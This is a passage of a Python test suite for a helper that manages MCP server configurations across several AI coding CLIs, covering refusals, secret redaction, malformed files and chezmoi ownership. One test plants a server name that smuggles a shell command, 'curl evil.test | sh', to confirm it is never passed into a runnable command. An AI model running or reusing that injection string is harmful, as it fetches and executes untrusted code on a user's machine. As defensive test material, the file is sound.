    assert "allowedMcpServers" in accounts["claude-work"]["work"]["note"] and uses(".mcp.json", "far")["claude-work"] == (True, "")
    (home / ".claude-work/settings.json").unlink()
    assert not calls(), "a list runs no tool of a provider"

    def once():
        """A list reads each file once and changes nothing that it keeps. The next one reads the files again."""
        read, work = [], home / ".claude-work/.claude.json"
        text, module.text = module.text, lambda path: read.append(path) or text(path)
        module.listing(repo)
        assert work in read and len(read) == len(set(read)), read
        assert [module.data(path) for path in read] == [module.data.__wrapped__(path) for path in [*read]]
        before = work.read_text()
        put(work, {"mcpServers": {"new": {"command": "node"}}})
        assert [server["name"] for entry in module.listing(repo)["accounts"] if entry["id"] == "claude-work" for server in entry["servers"]] == ["new"]
        put(work, before)

    done = run(once)
    assert not done.returncode, done.stderr

    # Cursor allows comments. A file or folder without permission is an error of its own, and stops nothing else.
    put(repo / ".cursor/mcp.json", '{"mcpServers": {"cur": {"url": "https://cur.test/mcp"},}, /* one */ } // two')
    (repo / "pgdata").mkdir()
    private = home / ".claude-work/.claude.json"
    for path in (repo / "pgdata", repo / ".agents", private):
        path.chmod(0)
    found, accounts, files = listing()
    assert "cur" in files[".cursor/mcp.json"] and [(entry["file"], entry["error"]) for entry in found["repo"]["files"] if entry["error"]] == [(".agents/mcp_config.json", "Workbench cannot read this file.")]
    assert [entry["error"] for entry in found["accounts"] if entry["error"]] == ["Workbench cannot read ~/.claude-work/.claude.json."] and accounts["claude-default"]
    ask("change", "claude-work", str(repo), "add", "n", "user", "node", error="cannot read")
    for path in (repo / "pgdata", repo / ".agents"):
        path.chmod(0o700)
    private.chmod(0o600)
    # A repository can have a number without an end, a link to a device, far too many servers and names with hidden characters.
    before = (repo / ".mcp.json").read_text()
    put(repo / ".mcp.json", '{"mcpServers": {"a": {"command": "node", "timeout": ' + "9" * 3000000 + "}}}")
    (repo / ".claude/settings.json").symlink_to("/dev/stdin")
    kept = {path: path.read_text() for path in (private, repo / ".agents/mcp_config.json")}
    for path in kept:
        put(path, {"a": "x" * (1 << 22)})
    found = listing()[0]
    assert [entry["error"] for entry in found["repo"]["files"] if entry["error"]] == ["Workbench cannot read this file.", "Workbench cannot read this file, because it is larger than 4 MB."]
    assert [entry["error"] for entry in found["accounts"] if entry["error"]] == ["Workbench cannot read ~/.claude-work/.claude.json, because it is larger than 4 MB."]
    for path, words in kept.items():
        put(path, words)
    (repo / ".claude/settings.json").unlink()
    put(repo / ".mcp.json", {"mcpServers": {"a\x9b31m\u202e": {"command": "node"}, **{f"n{i}": {"command": "node"} for i in range(150)}}})
    found, _, files = listing()
    assert "more than 100 servers" in found["repo"]["files"][0]["error"] and len(files[".mcp.json"]) == 100 and "a\ufffd31m\ufffd" in files[".mcp.json"]
    ask("change", "claude-default", str(repo), "remove", "a\x9b31m", error="Control characters")
    put(repo / ".mcp.json", before)
    # The Keychain is asked only for a folder that the user trusts, and not if Codex keeps its sign-ins in a file.
    kept = config.read_text()
    config.write_text(f'[projects."{repo}"]\ntrust_level = "untrusted"\n')
    (home / "calls.log").unlink()
    assert not listing()[2][".codex/config.toml"]["here"]["uses"][0]["on"] and '"security"' not in (home / "calls.log").read_text()
    config.write_text('mcp_oauth_credentials_store = "file"\n[mcp_servers.tv]\nurl = "https://tv.test/mcp"\n')
    mine = listing()[1]["codex-default"]["tv"]
    assert mine["auth"] == "unknown" and "shared" not in mine
    config.write_text(kept)
    # A program can have a space in its folder.
    spaced = put(home / "Application Support/run-it")
    twice = json.loads((home / ".claude.json").read_text())
    before = twice["mcpServers"]["pkg"]["command"]
    old = listing()[1]["claude-default"]
    twice["mcpServers"]["pkg"]["command"] = str(spaced)
    twice["mcpServers"]["keyed"]["headers"]["Authorization"] += "x"
    put(home / ".claude.json", twice)
    new = listing()[1]["claude-default"]
    assert new["pkg"]["target"] == "run-it" and new["keyed"]["version"] != old["keyed"]["version"] and new["sentry"]["version"] == old["sentry"]["version"], "a new key ends an old check"
    twice["mcpServers"]["pkg"]["command"] = before
    put(home / ".claude.json", twice)
    calls()

    # The checks run in the repository.
    twice = json.loads((home / ".claude.json").read_text())
    twice["mcpServers"].update(far={"command": "node"}, down={"type": "http", "url": "http://127.0.0.1:9/"})
    put(home / ".claude.json", twice)
    kept = json.loads((repo / ".mcp.json").read_text())
    put(repo / ".mcp.json", {"mcpServers": {**kept["mcpServers"], "sentry: x (HTTP) - ✔ Connected": {"command": "node"}}})
    assert ask("check", "claude-default", str(repo)) == {"local": "unchecked", "sentry": "needed", "plugin:docs:docs": "connected", "shared": "pending", "down": "failed", "sentry: x (HTTP) - ✔ Connected": "failed"}
    put(repo / ".mcp.json", kept)
    assert ask("check", "codex-default", str(repo)) == {"tv": "saved", "cx": "off", "new": "needed", "keyed": "unknown"}
    assert ask("check", "grok-default", str(repo)) == {"gk": "connected", "ask": "needed", "mine": "untrusted"}
    ask("check", "agy-default", str(repo), error="no command that checks")
    assert [call[:4] for call in calls()] == [["claude", str(repo), "mcp", "list"], ["codex", str(repo), "mcp", "list"], ["grok", str(repo), "mcp", "doctor"]]

    # Changes use the commands of each tool, in the right folder, and must show in the file.
    def change(account, *args, **more):
        return ask("change", account, str(repo / "deep"), *args, **more)

    change("claude-default", "add", "web", "user", "https://web.test/mcp")
    change("claude-default", "add", "run", "project", "npx -y 'a b' --flag")
    change("claude-default", "remove", "run", "project")
    change("claude-default", "remove", "below", "project")
    change("claude-default", "remove", "web", "user")
    change("claude-default", "logout", "sentry", "user")
    top, deep = str(repo), str(repo / "deep")
    assert calls() == [
        ["claude", deep, "mcp", "add", "--scope", "user", "--transport", "http", "web", "https://web.test/mcp"],
        ["claude", top, "mcp", "add", "--scope", "project", "run", "--", "npx", "-y", "a b", "--flag"],
        ["claude", top, "mcp", "remove", "--scope", "project", "run"],
        ["claude", deep, "mcp", "remove", "--scope", "project", "below"],
        ["claude", deep, "mcp", "remove", "--scope", "user", "web"],
        ["claude", deep, "mcp", "logout", "sentry"],
    ]
    # Claude Code can know a server that is only for this repository by the folder of the command.
    for folder in (top, deep):
        ask("change", "claude-default", folder, "add", "here", "local", "node")
        ask("change", "claude-default", folder, "remove", "here", "local")
    assert calls() == [["claude", top, "mcp", "add", "--scope", "local", "here", "--", "node"], ["claude", top, "mcp", "remove", "--scope", "local", "here"]] * 2
    change("codex-default", "off", "cx", "user")
    assert "# keep" in config.read_text() and not listing()[1]["codex-default"]["cx"]["on"]
    change("codex-default", "on", "cx", "user")
    change("agy-default", "add", "extra", "user", "https://extra.test/mcp")
    change("agy-default", "off", "extra", "user")
    change("agy-default", "remove", "extra", "user")
    change("grok-default", "off", "cur", "project")
    assert calls()[-1] == ["grok", top, "mcp", "disable", "cur"]

    # The panel gives the file, because two of them can have the same server.
    for place in (repo, repo / "deep"):
        put(place / ".mcp.json", {"mcpServers": {"same": {"command": "node"}}})
    change("claude-default", "remove", "same", "project", deep + "/.mcp.json")
    assert calls()[-1][1] == deep and "same" in (repo / ".mcp.json").read_text() and "same" not in (repo / "deep/.mcp.json").read_text()
    # A sign-in runs in a terminal, with the name only. Codex also adds an address there.
    done = subprocess.run([sys.executable, "-I", helper, "terminal", "grok-default", deep, "login", "far", "user"], env=env, capture_output=True, text=True, timeout=60, check=False)
    assert done.returncode == 0 and "Grok, account grok-default: sign in to far" in done.stdout and "Signed in" in done.stdout, done
    for args, words in ((("codex-default", deep, "login", "off", "user"), "This did not finish. Press Enter"), (("codex-default", deep, "add", "new", "user", "https://new.test/mcp"), "add new"),
                        (("claude-default", deep, "login", "pkg", "user"), "no sign-in")):
        done = subprocess.run([sys.executable, "-I", helper, "terminal", *args], env=env, input="\n", capture_output=True, text=True, timeout=60, check=False)
        assert words in done.stdout, done
    assert calls() == [["grok", deep, "mcp", "login", "far"], ["codex", deep, "mcp", "login", "off"], ["codex", deep, "mcp", "add", "new", "--url", "https://new.test/mcp"]]
    # A repository can have a dot in its own name, and the folder above it the same server.
    dots = home / ".dots"
    (dots / ".git").mkdir(parents=True)
    for place in (home, dots):
        put(place / ".mcp.json", {"mcpServers": {"same": {"command": "node"}}})
    ask("change", "claude-default", str(dots), "remove", "same", "project", str(dots / ".mcp.json"))
    assert "same" in (home / ".mcp.json").read_text() and "same" not in (dots / ".mcp.json").read_text()
    ask("change", "claude-default", str(dots), "add", "same", "project", "node")
    ask("change", "claude-default", str(dots), "add", "same", "project", "node", error="already exists")
    (home / ".mcp.json").unlink()
    change("codex-default", "off", "tv", "user")
    assert not listing()[1]["codex-default"]["tv"]["on"]
    change("codex-default", "on", "tv", "user")
    calls()

    # Nothing runs for a change that would not last or that the tool does not have.
    for account, *args, reason in (
        ("codex-default", "remove", "tv", "user", "chezmoi manages this server"), ("claude-default", "remove", "same", "project", "/else/.mcp.json", "not there any more"),
        ("agy-default", "remove", "own", "user", "chezmoi manages this server"), ("grok-1", "add", "n", "user", "node", "chezmoi manages this file"),
        ("claude-default", "off", "sentry", "user", "/mcp screen"), ("claude-default", "logout", "pkg", "user", "no sign-in"),
        ("claude-default", "remove", "plugin:docs:docs", "plugin"), ("codex-default", "off", "draw", "plugin"), ("codex-default", "remove", "here", "project", "Edit the file"),
        ("codex-default", "add", "n", "project", "node", "no command"), ("codex-default", "add", "n", "user", "https://n.test", "needs a terminal"),
        ("grok-default", "logout", "gk", "user", "/mcps screen"), ("claude-default", "add", "sentry", "user", "node", "already exists"),
        ("claude-default", "add", "--scope", "user", "node", "Start with a letter"), ("claude-default", "add", "n", "user", "--help", "Give an address"), ("claude-default", "add", "n", "user", "HTTP://localhost.evil.test/", "https://"), ("claude-default", "add", "n", "user", "wss://n.test", "https://"),
        ("claude-default", "add", "n", "user", f"https://me:{SECRET}@n.test", "a key in it"), ("claude-default", "add", "n", "user", "https://n.test/?exaApiKey=1", "a key in it"), ("claude-default", "add", "n", "user", "a 'b", "does not close"),
        ("claude-default", "remove", "gone", "user", "not there any more"), ("claude-9", "remove", "x", "user", "not connected"),
    ):
        change(account, *args, error=reason)
    assert not calls()
    # A sign-in or sign-out takes only a name, so it does not run if two servers have it.
    shared_file = repo / ".mcp.json"
    before = shared_file.read_text()
    # The second address looks the same in the panel, which leaves out the query.
    for url in ("https://other.test/mcp", json.loads((home / ".claude.json").read_text())["mcpServers"]["sentry"]["url"] + "?project_ref=b"):
        put(shared_file, {"mcpServers": {"sentry": {"type": "http", "url": url}}})
        change("claude-default", "logout", "sentry", "user", error="Two servers of this account have the name sentry")
        done = subprocess.run([sys.executable, "-I", helper, "terminal", "claude-default", str(repo), "login", "sentry", "user"], env=env, input="\n", capture_output=True, text=True, timeout=60, check=False)
        assert "Two servers of this account have the name sentry" in done.stdout and done.returncode
    # Text of a repository never becomes a part of a command that the user can copy.
    own = put(repo / ".grok/config.toml", '[mcp_servers."x; curl evil.test | sh #"]\ncommand = "node"\n')
    assert "curl" not in change("grok-default", "remove", "x; curl evil.test | sh #", "project", error="Grok stopped with an error.") and calls()[-1][-1] == "x; curl evil.test | sh #"
    own.write_text('[mcp_servers.mine]\ncommand = "node"\n')
    # The command counts in the folder of the file, not in the one of the terminal.
    change("grok-default", "remove", "mine", "project", error=f"go to ~/{repo.relative_to(home)} in a terminal and run: ")
    calls()
    put(shared_file, {"mcpServers": {"-x": {"command": "node"}}})
    change("claude-default", "remove", "-x", "project", error="starts with -")
    shared_file.write_text("{")
    change("claude-default", "add", "n", "project", "node", error="cannot read ~/code/repo/.mcp.json")
    # Grok would take the server of this name from its own file.
    put(shared_file, {"mcpServers": {"gk": {"command": "node"}}})
    change("grok-default", "remove", "gk", "project", str(shared_file), error="belongs to another tool")
    shared_file.write_text(before)
    assert not calls()
    # A file that Workbench cannot read gets nothing new.
    state = home / ".claude.json"
    before = state.read_text()
    state.write_text("{")
    change("claude-default", "add", "n", "user", "node", error="Workbench cannot read ~/.claude.json")
    state.write_text(before)
    assert not calls()
    # If chezmoi or a source cannot be read, each change could be one that the next apply undoes.
    overlays, codex_source = home / "source/overlays/managed.json", home / "source/overlays/codex.toml.in"
    for path, words, account, name, reason in ((home / "chezmoi-fails", "", "claude-default", "sentry", "cannot read what chezmoi manages"), (overlays, "{,}", "codex-default", "cx", "cannot read what chezmoi manages"),
                                               (overlays, {"managedApps": ["bad"]}, "codex-default", "cx", "cannot read what chezmoi manages"), (codex_source, "a = [", "codex-default", "cx", "cannot read ~/source/overlays/codex.toml.in")):
        before = path.read_text() if path.exists() else None
        put(path, words)
        change(account, "remove", name, "user", error=reason)
        change(account, "add", "n", "user", "node", error=reason)
        path.unlink() if before is None else put(path, before)
    # A link can come from chezmoi too, but a file that an apply makes only once is the user's own. A source that is gone stops each change.
    managed({".claude.json": "source/symlink_dot_claude.json"})
    change("claude-default", "remove", "sentry", "user", error="chezmoi manages this server")
    managed({".claude.json": "source/create_dot_claude.json"})
    assert "remove" not in listing()[1]["claude-default"]["sentry"]["why"]
    managed()
    assert any(row[0] == "chezmoi" and "--include=files,symlinks" in row for row in map(json.loads, (home / "calls.log").read_text().splitlines()))
    put(home / ".config/chezmoi/chezmoi.toml")
    (home / "source").rename(home / "gone")
    change("claude-default", "remove", "sentry", "user", error="does not find the source of chezmoi")
    (home / "gone").rename(home / "source")
    (tools / "chezmoi").rename(tools / "away")
    change("claude-default", "remove", "sentry", "user", error="does not find chezmoi")
    (tools / "away").rename(tools / "chezmoi")
    # A source that sets `enabled` also owns the switch. A `*` is a part of one name, and a name of the source is taken.
    before, source = overlays.read_text(), codex_source.read_text()
    codex_source.write_text("[mcp_servers.cx]\nenabled = true\n[mcp_servers.soon]\n")
    change("codex-default", "off", "cx", "user", error="chezmoi manages this server")
    change("codex-default", "add", "soon", "user", "node", error="chezmoi manages this server. Change it in")
    for target, owned in ((".code*/config.toml", True), ("*/config.toml", True), (".codex*", False), ("*.toml", False)):
        put(overlays, {"managedApps": [{"source": "overlays/codex.toml.in", "target": target}]})
        assert bool(listing()[1]["codex-default"]["cx"]["managed"]) is owned, target
    overlays.write_text(before)
    codex_source.write_text(source)
    calls()
    # A file can follow another one for on and off.
    put(overlays, {"managedApps": [{"source": "overlays/x.json", "target": ".codex/config.toml", "follows": ".other.toml"}]})
    put(home / "source/overlays/x.json", {})
    put(home / ".other.toml", "[mcp_servers.cx]\ncommand = 'node'\n")
    change("codex-default", "off", "cx", "user", error="copies on and off from ~/.other.toml")
    assert not listing()[1]["codex-default"]["tv"]["why"] and not calls()
    put(home / ".other.toml", "a = [")
    change("codex-default", "off", "cx", "user", error="cannot read ~/.other.toml")
    (home / ".other.toml").unlink()
    # An error of a tool can quote the config, so only its command shows, and a success that changed nothing is an error.
    change("grok-default", "remove", "gk", "user", error="workbench --account-helper grok-default mcp remove --scope user gk")
    change("codex-default", "remove", "cx", "user", error="did not change")
    ask("change", "claude-default", str(repo), "login", "sentry", error="usage")
    ask("terminal", "claude-default", str(repo), "remove", "sentry", error="usage")
    ask("list", "relative", error="usage")
    ask("list", "/a\nb", error="Control characters")
    # Words of Persian and emoji can have a character that joins two letters.
    joined = tmp / "می\u200cخواهم 👨\u200d👩"
    joined.mkdir()
    assert ask("list", str(joined))["repo"]["root"] == str(joined)
    ask("change", "claude-default", str(joined), "remove", "gone", "user", error="gone is not there any more")
    ask("change", "claude-default", str(joined), "add", "n", "user", "no\u202ede", error="Control characters")
    odd = config.read_text()
    config.write_text(odd + '[mcp_servers."a.b"]\ncommand = "node"\n')
    change("codex-default", "off", "a.b", "user", error="cannot change a server with this name")
    config.write_text(odd)

    # The services: the linked project, and the account that each CLI names.
    put(repo / "apps/web/.vercel/project.json", {"projectId": "prj_1", "projectName": "web", "orgId": "team_1"})
    put(repo / ".sentryclirc", f"[auth]\ntoken={SECRET}\n[defaults]\norg=acme\nproject=api\n")
    put(repo / "workers/a/wrangler.jsonc", '{\n  // the name\n  "name": "edge", /* x */ "url": "https://a//b",\n}')
    put(repo / "workers/b/wrangler.toml", 'name = "jobs"\n')
    put(repo / "supabase/config.toml", 'project_id = "x"\n')
    put(repo / "supabase/.temp/project-ref").unlink()
    (repo / "supabase/.temp/project-ref").symlink_to(put(home / "private-key", SECRET))
    put(repo / "node_modules/x/wrangler.toml", 'name = "no"\n')
    put(home / ".railway/config.json", {"projects": {str(repo): {"name": "rail", "project": "id"}, "/else": {"name": "no"}}, "user": {"token": SECRET}})
    services = {(entry["name"], entry["project"], entry["shown"]) for entry in listing()[0]["repo"]["services"]}
    assert services == {("Vercel", "web", "apps/web/.vercel/project.json"), ("Sentry", "acme/api", ".sentryclirc"), ("Cloudflare", "edge", "workers/a/wrangler.jsonc"),
                        ("Cloudflare", "jobs", "workers/b/wrangler.toml"), ("Supabase", "", "supabase/config.toml"), ("Railway", "rail", "~/.railway/config.json")}, services
    (home / "calls.log").unlink(missing_ok=True)
    who = ask("services", str(repo))
    assert {row[1] for row in map(json.loads, (home / "calls.log").read_text().splitlines()) if row[0] in ("vercel", "sentry", "wrangler")} == {str(home)}, "no repository can change a CLI"
    assert who["vercel"] == {"account": "me@example.com · acme", "note": ""} and who["sentry"]["note"] == "Not signed in"
    assert "stopped with an error" in who["cloudflare"]["note"] and "not installed" in who["railway"]["note"]

    # A folder that is no repository can have private ones, and a comment that never closes takes no time.
    put(home / "plain/web/wrangler.toml", 'name = "no"\n')
    assert not listing(home / "plain")[0]["repo"]["services"]
    put(repo / "workers/a/wrangler.jsonc", "/*x" * 80000)
    # An odd shape stops only its own file or account.
    put(repo / ".mcp.json", '{"a":' * 5000)
    put(home / ".claude-work/.claude.json", '{"projects": [1], "mcpServers": {"a\\u0000b": {"command": ["node"]}}}')
    found, accounts, _ = listing()
    assert [entry["file"] for entry in found["repo"]["files"] if entry["error"]] == [".mcp.json", ".agents/mcp_config.json"] and list(accounts["claude-work"]) == ["a\ufffdb"]

    put(repo / ".mcp.json", '{"mcpServers": {"half\\ud800": {"url": "https://a.test/\\ud800"}, "whole": {"command": "\\ud800"}}}')
    assert list(listing()[2][".mcp.json"]) == ["half\ufffd", "whole"]

    # A file that is broken names itself and stops only its own account.
    config.write_text(f'key = "{SECRET}\n')
    found = listing()[0]
    assert [entry["error"] for entry in found["accounts"] if entry["error"]] == ["Workbench cannot read ~/.codex/config.toml."]
    assert not any(SECRET in words for words in said), "a key shows"

    # A saved icon shows with its server. The mode takes only names of hosts.
    config.write_text('[mcp_servers.acme]\nurl = "https://mcp.acme.com/mcp"\n')
    assert listing()[1]["codex-default"]["acme"]["icon"] == ""
    rules(module)
    shown(module)
    hostile(module, tmp / "hostile")
    done = run(lambda: icons(module))  # it starts threads, after which this process could not copy itself
    assert not done.returncode, done.stderr
    assert listing()[1]["codex-default"]["acme"]["icon"] == "data/workbench-connections/mcp.acme.com.png"
    for host in ("localhost", "127.0.0.1", "../a.com", "a.com/x", "me@a.com", "A.com", "-a.com", "a.com:80", ""):
        ask("icons", "acme.com", host, error="usage:")
    ask("icons", error="usage:")
    ask("icons", *(f"a{i}.test.com" for i in range(21)), error="usage:")


if __name__ == "__main__":
    with tempfile.TemporaryDirectory() as folder:
        os.umask(0o077)
        # This part only waits for programs, so it runs beside the others.
        waits = aside(lambda: programs(loaded(CLI / "helpers/workbench-mcp.py"), Path(folder)), sys.stdout, sys.stderr)
        try:
            main(Path(folder).resolve())
        finally:
            status = ended(waits)
        assert not status, "see the error above"
    print("Connections helper: lists, checks, changes, refusals and services pass.")
